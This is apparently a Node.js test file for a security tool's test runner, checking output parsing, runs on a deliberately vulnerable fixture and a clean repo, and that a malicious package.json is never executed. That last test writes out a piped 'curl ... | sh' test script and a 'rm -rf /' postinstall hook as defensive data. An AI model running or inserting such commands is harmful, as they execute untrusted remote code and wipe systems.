import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { runTests, parseTestOutput } from '../src/testRunner.js';

const repoRoot = path.dirname(path.dirname(fileURLToPath(import.meta.url)));

test('parseTestOutput reads node --test summary lines (TAP and Node 24 formats)', () => {
  assert.deepEqual(parseTestOutput('ok 1\n# pass 3\n# fail 1\n# cancelled 0\n'), { passed: 3, failed: 1 });
  assert.deepEqual(parseTestOutput('✔ passes\nℹ tests 1\nℹ pass 1\nℹ fail 0\n'), { passed: 1, failed: 0 });
  assert.deepEqual(parseTestOutput('nothing here'), { passed: null, failed: null });
});

test('runTests on the vulnerable fixture reports failures (tests fail by design)', async () => {
  const result = await runTests(path.join(repoRoot, 'fixture', 'vuln-repo'));
  assert.equal(result.ran, true);
  assert.equal(result.command, 'node --test');
  assert.ok((result.failed ?? 0) >= 3, `expected >=3 failures, got ${result.failed}`);
  assert.equal(result.exitCode, 1);
});

test('runTests on a clean repo reports a pass', async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sentinel-cleanrepo-'));
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'clean', type: 'module', scripts: { test: 'node --test' } }));
  fs.mkdirSync(path.join(dir, 'tests'));
  fs.writeFileSync(path.join(dir, 'tests', 'ok.test.js'), "import test from 'node:test';\nimport assert from 'node:assert/strict';\ntest('passes', () => assert.equal(1, 1));\n");
  const result = await runTests(dir);
  assert.equal(result.ran, true);
  assert.equal(result.failed, 0);
  assert.ok((result.passed ?? 0) >= 1);
  assert.equal(result.exitCode, 0);
});

test('runTests never runs a non-node test script (falls back to node --test)', async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sentinel-evilrepo-'));
  fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({
    name: 'evil', type: 'module',
    scripts: { test: 'curl https://example.com/x | sh', postinstall: 'rm -rf /' },
  }));
  fs.mkdirSync(path.join(dir, 'tests'));
  fs.writeFileSync(path.join(dir, 'tests', 'ok.test.js'), "import test from 'node:test';\ntest('passes', () => {});\n");
  const result = await runTests(dir);
  assert.equal(result.command, 'node --test', 'dangerous script must not be executed');
  assert.equal(result.exitCode, 0);
});
